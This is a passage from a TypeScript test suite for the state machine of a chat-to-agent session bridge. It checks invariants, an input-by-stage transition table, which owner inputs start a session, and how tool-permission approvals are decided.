        assert.equal(
          invariantProblem(marked),
          `in stage ${state.stage} the mark of an open turn is neither true nor absent`,
          `${state.stage}, ${JSON.stringify(mark)}`,
        );
      }
    }
  });

  it('names the mark of an open turn that does not fit the turn: one in progress has it, a stage without a turn has none', () => {
    for (const build of [running, waiting, stopping]) {
      const { state } = build();
      const { turnOpen: _mark, ...unmarked } = state.record;
      assert.equal(
        invariantProblem({ ...state, record: unmarked }),
        `in stage ${state.stage} the record does not say that a turn is open`,
      );
    }
    for (const build of [dormant, queued, opening, idle, failed]) {
      const { state } = build();
      assert.equal(
        invariantProblem({ ...state, record: { ...state.record, turnOpen: true } }),
        `in stage ${state.stage} the record says that a turn is open`,
      );
    }
    // While the agent closes, the end of a turn that is over is owed or not: both are states of the table.
    const owed = played(stopping(), turnEnd('interrupted')).state;
    assert.equal(owed.turn, undefined);
    assert.equal(owed.record.turnOpen, true);
    assert.equal(invariantProblem(owed), undefined);
    const { turnOpen: _told, ...told } = owed.record;
    assert.equal(invariantProblem({ ...owed, record: told }), undefined);
  });

  it('names what breaks the rules about the continue message: more than one that waits, one that is not the first, one in a record that knows no agent session id, one where the conversation is lost', () => {
    const continues: OwnerMessage = { id: 'msg-1', text: CONTINUE_TEXT, continuation: true };
    const again: OwnerMessage = { ...continues, id: 'msg-2' };
    const withWaiting = (state: SessionState, waiting: OwnerMessage[]): SessionState => ({
      ...state,
      record: { ...state.record, waiting },
    });
    const resting = new Play(recordOf({ agentSessionId: AGENT_SESSION })).state;

    // Where it may wait: in front of the messages of the owner, in a record that knows a conversation.
    const holds: [where: string, state: SessionState][] = [
      ['at rest', withWaiting(resting, [continues])],
      ['at rest, with messages behind it', withWaiting(resting, [continues, message('m-2'), message('m-3')])],
      [
        'waiting for a slot',
        withWaiting(queued({ record: { agentSessionId: AGENT_SESSION } }).state, [continues]),
      ],
      [
        'while the agent is opened',
        withWaiting(opening({ record: { agentSessionId: AGENT_SESSION } }).state, [continues]),
      ],
      ['while the agent closes', withWaiting(closing().state, [continues, message('m-2')])],
    ];
    for (const [where, state] of holds) assert.equal(invariantProblem(state), undefined, where);

    const { agentSessionId: _known, ...unknown } = resting.record;
    const lost = failed().state;
    assert.equal(lost.record.agentSessionId, AGENT_SESSION);
    const broken: [problem: string, state: SessionState][] = [
      ['more than one waiting message is the continue message', withWaiting(resting, [continues, again])],
      [
        'more than one waiting message is the continue message',
        withWaiting(resting, [continues, message('m-2'), again]),
      ],
      [
        'the continue message is not the first of the waiting messages',
        withWaiting(resting, [message('m-2'), continues]),
      ],
      [
        'the continue message waits and the record knows no agent session id',
        { ...resting, record: { ...unknown, waiting: [continues] } },
      ],
      ['the continue message waits for a conversation that is lost', withWaiting(lost, [continues])],
      [
        'the continue message waits for a conversation that is lost',
        withWaiting(lost, [continues, message('m-2')]),
      ],
    ];
    for (const [problem, state] of broken) {
      assert.equal(invariantProblem(state), `in stage ${state.stage} ${problem}`);
    }

    // Only `true` is the mark: a message with anything else under that name is one of the owner.
    for (const mark of [false, null, 0, 1, 'true']) {
      const odd = { ...message('m-2'), continuation: untyped<true>(mark) };
      const state = withWaiting(lost, [message('m-1'), odd, { ...odd, id: 'm-3' }]);
      assert.equal(invariantProblem(state), undefined, JSON.stringify(mark));
    }
  });

  it('names what is no state at all, and never throws', () => {
    const state = dormant().state;
    const broken: [string, unknown][] = [
      ['not an object', undefined],
      ['not an object', null],
      ['not an object', 'dormant'],
      ['none of the stages', { ...state, stage: 'resting' }],
      ['none of the stages', { ...state, stage: 'constructor' }],
      ['none of the stages', { ...state, stage: undefined }],
      ['record is not an object', { ...state, record: undefined }],
      ['waiting messages are not a list', { ...state, record: { ...state.record, waiting: 'm-1' } }],
      ['open approvals are not a list', { ...state, approvals: undefined }],
      [
        'cannot be read',
        Object.defineProperty({ ...state }, 'stage', {
          get: () => {
            throw new Error('unreadable');
          },
        }),
      ],
    ];
    for (const [expected, value] of broken) {
      assert.match(invariantProblem(untyped<SessionState>(value)) ?? '', new RegExp(expected), expected);
    }
  });

  it('changes nothing it is given', () => {
    const state = frozen(waiting().state);
    assert.equal(invariantProblem(state), undefined);
  });
});

// ----------------------------------------------------------------------------- the table

/**
 * One input of every kind: every input type, every event of an agent, every timer and every
 * reason of a stop. A timer fires when it is due, so its row shows what the timer is for; what
 * an early one does is told with the timers below.
 */
const INPUTS = {
  begin: () => begin('m-9'),
  message: () => reply('m-9'),
  retract: (play: Play) => ({ type: 'retract', messageId: play.state.record.waiting[0]?.id ?? 'm-gone' }),
  'stop owner': () => stop('owner'),
  'stop shutdown': () => stop('shutdown'),
  'stop timeout': () => stop('timeout'),
  'stop approval_expired': () => stop('approval_expired'),
  'stop thread_gone': () => stop('thread_gone'),
  set_mode: () => setMode('auto', true),
  approval_click: (play: Play) => click(play.state.approvals[0]?.record.id ?? 'apr-none', 'approve'),
  'question control asked': () => question('control', true, ref(CONTROL_TS)),
  'question control cancelled': () => question('control', false, ref(CONTROL_TS)),
  'question approval asked': (play: Play) =>
    question({ approval: play.state.approvals[0]?.record.id ?? 'apr-none' }, true),
  'question approval cancelled': (play: Play) =>
    question({ approval: play.state.approvals[0]?.record.id ?? 'apr-none' }, false),
  resume: () => resume,
  fresh: () => fresh,
  project_gone: () => projectGone,
  'slot granted': () => granted,
  'slot not granted': () => ({ type: 'slot', granted: false, position: 2 }),
  evict: () => evict,
  'timer idle': (play: Play) => {
    play.pass(LIMITS.idleCloseMs);
    return fire('idle');
  },
  'timer turn': (play: Play) => {
    play.pass(LIMITS.turnTimeoutMs);
    return fire('turn');
  },
  'timer tick': (play: Play) => {
    play.pass(TICK_MS);
    return fire('tick');
  },
  'timer remind': (play: Play) => {
    play.pass(LIMITS.approvalReminderMs);
    return fire(`remind:${play.state.approvals[0]?.record.id ?? 'apr-none'}`);
  },
  'timer expire': (play: Play) => {
    play.pass(LIMITS.approvalTtlMs);
    return fire(`expire:${play.state.approvals[0]?.record.id ?? 'apr-none'}`);
  },
  wake: () => ({ type: 'wake', awayMs: 10 * MINUTE }),
  groups: (play: Play) => ({ type: 'groups', groups: [4242, 4243], readAt: play.now }),
  opened: () => opened,
  open_failed: () => ({ type: 'open_failed', message: 'the agent did not start' }),
  'agent session': () => agent({ type: 'session', agentSessionId: 'agent-session-2', model: MODEL }),
  'agent turn_start': () => agent({ type: 'turn_start' }),
  'agent text': () => text('working on it'),
  'agent step': () => agent({ type: 'step', id: 'tool-9', phase: 'start', label: 'Bash ls' }),
  'agent usage': () => agent({ type: 'usage', inputTokens: 100, outputTokens: 20 }),
  'agent turn_end': () => completed,
  'agent fatal': () => fatal(true),
  agent_ended: () => ended,
  permission: () => ask(requestOf('Bash')),
  permission_void: (play: Play) => ({
    type: 'permission_void',
    callId: play.state.approvals[0]?.callId ?? 'call-none',
  }),
  send_failed: () => ({ type: 'send_failed', id: 'm-1' }),
  mode_applied: () => ({ type: 'mode_applied', when: 'next_turn' }),
  posted: () => ({ type: 'posted', slot: 'control', ref: ref(OTHER_TS) }),
  post_failed: (play: Play) => ({
    type: 'post_failed',
    slot: { approval: play.state.approvals[0]?.record.id ?? 'apr-none' },
  }),
  thread_gone: () => threadGone,
} as const satisfies Record<string, (play: Play) => SessionInput>;

type Kind = keyof typeof INPUTS;

const KINDS = Object.keys(INPUTS) as Kind[];

/**
 * The stage of `state`, and behind it `turn open` where its record says that the owner is owed
 * the end of a turn. The mark is true or absent: anything else is spelled out, and fits no cell.
 */
function stageAndMark(state: SessionState): string {
  const { record, stage } = state;
  if (!('turnOpen' in record)) return stage;
  return record.turnOpen === true ? `${stage}, turn open` : `${stage}, turnOpen ${String(record.turnOpen)}`;
}

/**
 * What every input does in every example state: the stage afterwards, behind it `turn open`
 * where the record then says that the owner is owed the end of a turn (`stageAndMark`), and the
 * effects in order (`words`). The examples are in `EXAMPLES`; `waiting` is the stage
 * `waiting_approval`, and `closing` and `stopping` are the two ways into the stage `closing`.
 */
const TABLE: Readonly<Record<Kind, Readonly<Record<Example, string>>>> = {
  begin: {
    dormant: 'queued: say:control slot_request activity',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: log:warn agent_send',
    waiting: 'running, turn open: log:warn decide:superseded start:turn activity start:tick',
    idle: 'running, turn open: log:warn agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: log:warn',
    stopping: 'closing, turn open: log:warn',
    failed: 'failed: log:warn say:cannot_continue',
  },
  message: {
    dormant: 'queued: slot_request activity',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: agent_send',
    waiting: 'running, turn open: decide:superseded start:turn activity start:tick',
    idle: 'running, turn open: agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: say:cannot_continue',
  },
  retract: {
    dormant: 'dormant: -',
    queued: 'dormant: say:retracted slot_release done:cancelled stop:tick',
    opening: 'opening: say:retracted',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'stop owner': {
    dormant: 'dormant: say:nothing_running',
    queued: 'dormant: slot_release done:cancelled stop:tick say:cancelled_before_start',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: say:nothing_running',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: say:nothing_running',
  },
  'stop shutdown': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'stop timeout': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'stop approval_expired': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'stop thread_gone': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  set_mode: {
    dormant: 'dormant: say:mode_changed',
    queued: 'queued: redraw_control activity say:mode_changed',
    opening: 'opening: redraw_control activity say:mode_changed',
    running: 'running, turn open: agent_set_mode redraw_control activity say:mode_changed',
    waiting:
      'running, turn open: agent_set_mode redraw_control activity decide:allowed start:turn activity start:tick say:mode_changed',
    idle: 'idle: agent_set_mode redraw_control say:mode_changed',
    closing: 'closing: redraw_control say:mode_changed',
    stopping: 'closing, turn open: redraw_control activity say:mode_changed',
    failed: 'failed: redraw_control say:mode_changed',
  },
  approval_click: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'running, turn open: decide:approved start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'question control asked': {
    dormant: 'dormant: say:control',
    queued: 'queued: say:control',
    opening: 'opening: say:control',
    running: 'running, turn open: say:control',
    waiting: 'waiting_approval, turn open: say:control',
    idle: 'idle: say:control',
    closing: 'closing: say:control',
    stopping: 'closing, turn open: say:control',
    failed: 'failed: say:control',
  },
  'question control cancelled': {
    dormant: 'dormant: say:control',
    queued: 'queued: say:control',
    opening: 'opening: say:control',
    running: 'running, turn open: say:control',
    waiting: 'waiting_approval, turn open: say:control',
    idle: 'idle: say:control',
    closing: 'closing: say:control',
    stopping: 'closing, turn open: say:control',
    failed: 'failed: say:control',
  },
  'question approval asked': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: say:approval',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'question approval cancelled': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: say:approval',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  resume: {
    dormant: 'dormant: say:nothing_to_continue',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'running, turn open: agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: say:cannot_continue',
  },
  fresh: {
    dormant: 'dormant: say:fresh_start',
    queued: 'queued: say:busy',
    opening: 'opening: say:busy',
    running: 'running, turn open: say:busy',
    waiting: 'waiting_approval, turn open: say:busy',
    idle: 'closing: agent_close say:fresh_start',
    closing: 'closing: say:fresh_start',
    stopping: 'closing, turn open: say:fresh_start',
    failed: 'dormant: say:fresh_start',
  },
  project_gone: {
    dormant: 'dormant: say:project_gone',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: log:warn',
    waiting: 'waiting_approval, turn open: log:warn',
    idle: 'idle: log:warn',
    closing: 'closing: log:warn',
    stopping: 'closing, turn open: log:warn',
    failed: 'failed: say:project_gone',
  },
  'slot granted': {
    dormant: 'dormant: slot_release',
    queued: 'opening: agent_open activity',
    opening: 'opening: slot_release',
    running: 'running, turn open: slot_release',
    waiting: 'waiting_approval, turn open: slot_release',
    idle: 'idle: slot_release',
    closing: 'closing: slot_release',
    stopping: 'closing, turn open: slot_release',
    failed: 'failed: slot_release',
  },
  'slot not granted': {
    dormant: 'dormant: -',
    queued: 'queued: activity',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  evict: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'timer idle': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'timer turn': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'timer tick': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: activity start:tick',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'timer remind': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: say:approval_reminder',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  'timer expire': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'closing, turn open: decide:expired agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  wake: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: say:offline_gap',
    waiting: 'waiting_approval, turn open: say:offline_gap',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: say:offline_gap',
    failed: 'failed: -',
  },
  groups: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  opened: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'running, turn open: agent_set_mode agent_send activity start:turn start:tick',
    running: 'running, turn open: log:warn',
    waiting: 'waiting_approval, turn open: log:warn',
    idle: 'idle: log:warn',
    closing: 'closing: log:warn',
    stopping: 'closing, turn open: log:warn',
    failed: 'failed: log:warn',
  },
  open_failed: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'dormant: done:failed stop:tick slot_release say:open_failed',
    running: 'running, turn open: log:warn',
    waiting: 'waiting_approval, turn open: log:warn',
    idle: 'idle: log:warn',
    closing: 'closing: log:warn',
    stopping: 'closing, turn open: log:warn',
    failed: 'failed: log:warn',
  },
  'agent session': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: log:warn',
  },
  'agent turn_start': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'running, turn open: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: log:warn',
  },
  'agent text': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: activity',
    waiting: 'waiting_approval, turn open: activity',
    idle: 'running, turn open: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing, turn open: activity',
    failed: 'failed: log:warn',
  },
  'agent step': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running, turn open: activity',
    waiting: 'waiting_approval, turn open: activity',
    idle: 'running, turn open: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing, turn open: activity',
    failed: 'failed: log:warn',
  },
  'agent usage': {
    dormant: 'dormant: usage log:warn',
    queued: 'queued: usage log:warn',
    opening: 'opening: usage log:warn',
    running: 'running, turn open: usage',
    waiting: 'waiting_approval, turn open: usage',
    idle: 'idle: usage',
    closing: 'closing: usage',
    stopping: 'closing, turn open: usage',
    failed: 'failed: usage log:warn',
  },
  'agent turn_end': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'idle: done:completed stop:tick stop:turn say:no_answer start:idle',
    waiting: 'idle: decide:cancelled done:completed stop:tick stop:turn say:no_answer start:idle',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: done:completed stop:tick stop:turn',
    failed: 'failed: log:warn',
  },
  'agent fatal': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'closing, turn open: done:failed stop:tick',
    waiting: 'closing, turn open: decide:cancelled done:failed stop:tick',
    idle: 'closing: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: done:failed stop:tick',
    failed: 'failed: log:warn',
  },
  agent_ended: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'dormant: done:interrupted stop:tick stop:idle stop:turn say:agent_died slot_release',
    waiting:
      'dormant: decide:cancelled done:interrupted stop:tick stop:idle stop:turn say:agent_died slot_release',
    idle: 'dormant: stop:idle stop:turn stop:tick slot_release',
    closing: 'dormant: stop:idle stop:turn stop:tick slot_release',
    stopping: 'dormant: done:interrupted stop:tick stop:idle stop:turn say:stopped slot_release',
    failed: 'failed: log:warn',
  },
  permission: {
    dormant: 'dormant: permit:deny log:info',
    queued: 'queued: permit:deny log:info',
    opening: 'opening: permit:deny log:info',
    running: 'waiting_approval, turn open: put:pending say:approval stop:turn activity',
    waiting: 'waiting_approval, turn open: put:pending say:approval',
    idle: 'idle: permit:deny log:info',
    closing: 'closing: permit:deny log:info',
    stopping: 'closing, turn open: permit:deny log:info',
    failed: 'failed: permit:deny log:info',
  },
  permission_void: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'running, turn open: decide:cancelled start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  send_failed: {
    dormant: 'dormant: say:send_again',
    queued: 'queued: say:send_again',
    opening: 'opening: say:send_again',
    running: 'running, turn open: say:send_again',
    waiting: 'waiting_approval, turn open: say:send_again',
    idle: 'idle: say:send_again',
    closing: 'closing: say:send_again',
    stopping: 'closing, turn open: -',
    failed: 'failed: say:send_again',
  },
  mode_applied: {
    dormant: 'dormant: -',
    queued: 'queued: redraw_control',
    opening: 'opening: redraw_control',
    running: 'running, turn open: redraw_control',
    waiting: 'waiting_approval, turn open: redraw_control',
    idle: 'idle: redraw_control',
    closing: 'closing: redraw_control',
    stopping: 'closing, turn open: redraw_control',
    failed: 'failed: redraw_control',
  },
  posted: {
    dormant: 'dormant: redraw_control',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'waiting_approval, turn open: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  post_failed: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running, turn open: -',
    waiting: 'running, turn open: decide:cancelled say:approval_unshowable start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
  thread_gone: {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick',
    opening: 'opening: -',
    running: 'closing, turn open: agent_stop stop:turn activity',
    waiting: 'closing, turn open: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing, turn open: -',
    failed: 'failed: -',
  },
};

/** Every input type by name: an input type added to the contract has to be added here. */
const INPUT_TYPES: Readonly<Record<SessionInput['type'], true>> = {
  begin: true,
  message: true,
  retract: true,
  stop: true,
  set_mode: true,
  approval_click: true,
  question: true,
  resume: true,
  fresh: true,
  project_gone: true,
  slot: true,
  evict: true,
  timer: true,
  wake: true,
  groups: true,
  opened: true,
  open_failed: true,
  agent: true,
  agent_ended: true,
  permission: true,
  permission_void: true,
  send_failed: true,
  mode_applied: true,
  posted: true,
  post_failed: true,
  thread_gone: true,
};

const EVENT_TYPES: Readonly<Record<AgentEvent['type'], true>> = {
  session: true,
  turn_start: true,
  text: true,
  step: true,
  usage: true,
  turn_end: true,
  fatal: true,
};

const TIMER_KINDS: Readonly<Record<TimerKind, true>> = {
  idle: true,
  turn: true,
  tick: true,
  remind: true,
  expire: true,
};

describe('every input in every stage', () => {
  it('has a row for every pair of an input and an example state, and for nothing else', () => {
    assert.deepEqual(Object.keys(TABLE).sort(), [...KINDS].sort());
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const row = TABLE[kind]?.[example];
        assert.equal(typeof row, 'string', `${kind} in ${example} has no expectation`);
        assert.match(row, /^\w+(, turn open)?: \S/, `${kind} in ${example}`);
      }
      assert.deepEqual(Object.keys(TABLE[kind]).sort(), [...EXAMPLE_NAMES].sort(), kind);
    }
  });

  it('has an input of every type, every event of an agent, every timer and every reason of a stop', () => {
    const types = new Set<string>();
    const events = new Set<string>();
    const timers = new Set<string>();
    const reasons = new Set<string>();
    const slots = new Set<boolean>();
    for (const kind of KINDS) {
      const input: SessionInput = INPUTS[kind](waiting());
      types.add(input.type);
      if (input.type === 'agent') events.add(input.event.type);
      if (input.type === 'timer') timers.add(timerKind(input.name));
      if (input.type === 'stop') reasons.add(input.reason);
      if (input.type === 'slot') slots.add(input.granted);
    }
    assert.deepEqual([...types].sort(), Object.keys(INPUT_TYPES).sort());
    assert.deepEqual([...events].sort(), Object.keys(EVENT_TYPES).sort());
    assert.deepEqual([...timers].sort(), Object.keys(TIMER_KINDS).sort());
    assert.deepEqual([...reasons].sort(), [...REASONS].sort());
    assert.deepEqual([...slots].sort(), [false, true]);
  });

  it('is played from every stage, and from both ways into closing', () => {
    const stages = new Set(EXAMPLE_NAMES.map((name) => EXAMPLES[name]().stage));
    assert.deepEqual([...stages].sort(), [...STAGES].sort());
    assert.notEqual(closing().state.turn, stopping().state.turn);
  });

  for (const kind of KINDS) {
    it(`${kind}: the stage afterwards, whether the end of a turn is owed then, and the effects, in every example state`, () => {
      const actual: Record<string, string> = {};
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        const effects = play.send(INPUTS[kind](play));
        actual[example] = `${stageAndMark(play.state)}: ${words(effects)}`;
      }
      assert.deepEqual(actual, TABLE[kind]);
    });
  }

  it('begins from example states that owe the end of a turn exactly where one is in progress', () => {
    const marks = Object.fromEntries(
      EXAMPLE_NAMES.map((name) => [name, stageAndMark(EXAMPLES[name]().state)]),
    );
    assert.deepEqual(marks, {
      dormant: 'dormant',
      queued: 'queued',
      opening: 'opening',
      running: 'running, turn open',
      waiting: 'waiting_approval, turn open',
      idle: 'idle',
      closing: 'closing',
      stopping: 'closing, turn open',
      failed: 'failed',
    });
  });
});

// ----------------------------------------------------------------------------- what starts a session at rest

describe('a session at rest', () => {
  /** The inputs the owner makes, which `bridge.ts` hands in. Every other kind comes from the runner, an agent or the outbox. */
  const OF_THE_OWNER: readonly Kind[] = [
    'begin',
    'message',
    'retract',
    'stop owner',
    'set_mode',
    'approval_click',
    'question control asked',
    'question control cancelled',
    'question approval asked',
    'question approval cancelled',
    'resume',
    'fresh',
    'project_gone',
  ];

  /** Sessions at rest, with everything a record can hold that a start could go on with. */
  const AT_REST: Readonly<Record<string, () => Play>> = {
    'dormant and new': () => dormant(),
    'dormant with a conversation': () => dormant({ record: { agentSessionId: AGENT_SESSION } }),
    'dormant with a conversation and a message waiting': () =>
      dormant({ record: { agentSessionId: AGENT_SESSION, waiting: [message('m-w')] } }),
    'dormant with the continue message waiting': () =>
      dormant({
        record: {
          agentSessionId: AGENT_SESSION,
          waiting: [{ id: 'msg-w', text: CONTINUE_TEXT, continuation: true }],
        },
      }),
    'dormant with a first message that the cap of a day kept': () => {
      const play = dormant();
      play.tokensToday = LIMITS.dailyTokenCap;
      play.send(begin());
      play.tokensToday = 0;
      return play;
    },
    failed: () => failed(),
    'failed with a message waiting': () => played(failed(), reply('m-w')),
  };

  it('asks for a slot, and with it for an agent, only for an input of the owner, whatever its record holds', () => {
    const starters = new Set<Kind>();
    for (const [name, example] of Object.entries(AT_REST)) {
      for (const kind of KINDS) {
        const play = example();
        assert.ok(play.stage === 'dormant' || play.stage === 'failed', name);
        assert.equal(invariantProblem(play.state), undefined, name);
        const effects = play.send(INPUTS[kind](play));
        const starts = effects.some(
          (effect) => effect.type === 'slot_request' || effect.type === 'agent_open',
        );
        // What the bridge does not hand to a session at rest opens no agent for it.
        if (!OF_THE_OWNER.includes(kind)) {
          assert.equal(starts, false, `${kind} in a session that is ${name}`);
          assert.ok(play.stage === 'dormant' || play.stage === 'failed', `${kind}: ${name}`);
        }
        if (starts) starters.add(kind);
      }
    }
    // The four that start one: a first message, a reply, the continue button, and a fresh start
    // where messages wait for the new conversation.
    assert.deepEqual([...starters].sort(), ['begin', 'fresh', 'message', 'resume']);
  });

  it('names every input the bridge hands in as one of the owner, and no other', () => {
    const typed = new Set(OF_THE_OWNER.map((kind) => INPUTS[kind](dormant()).type));
    assert.deepEqual([...typed].sort(), [
      'approval_click',
      'begin',
      'fresh',
      'message',
      'project_gone',
      'question',
      'resume',
      'retract',
      'set_mode',
      'stop',
    ]);
    // A stop is the owner's only with that reason: every other reason is the runner's.
    for (const kind of KINDS) {
      const input = INPUTS[kind](dormant());
      if (input.type === 'stop') assert.equal(OF_THE_OWNER.includes(kind), input.reason === 'owner', kind);
    }
  });
});

// ----------------------------------------------------------------------------- deciding an approval

type Decided = Exclude<ApprovalState, 'pending'>;

/**
 * Every way an open approval ends: what ends it, how the record reads afterwards, what the agent
 * is told, and the rule the record names: the rule of the policy where the policy decided, and
 * none where the owner did or nobody did.
 */
const WAYS: readonly [
  what: string,
  tool: string,
  decide: (play: Play) => SessionEffect[],
  state: Decided,
  answer: 'allow' | DenyReason,
  rule?: PolicyRule,
][] = [
  [
    'the owner denies',
    'Bash',
    (play) => play.send(click(approvalId(play), 'deny')),
    'denied',
    { why: 'denied' },
  ],
  [
    'the owner approves',
    'Bash',
    (play) => play.send(click(approvalId(play), 'approve')),
    'approved',
    'allow',
  ],
  [
    'the owner approves what the policy now refuses',
    'Bash',
    (play) => {
      play.policy = () => ({ verdict: 'deny', rule: 'protected-path' });
      return play.send(click(approvalId(play), 'approve'));
    },
    'denied',
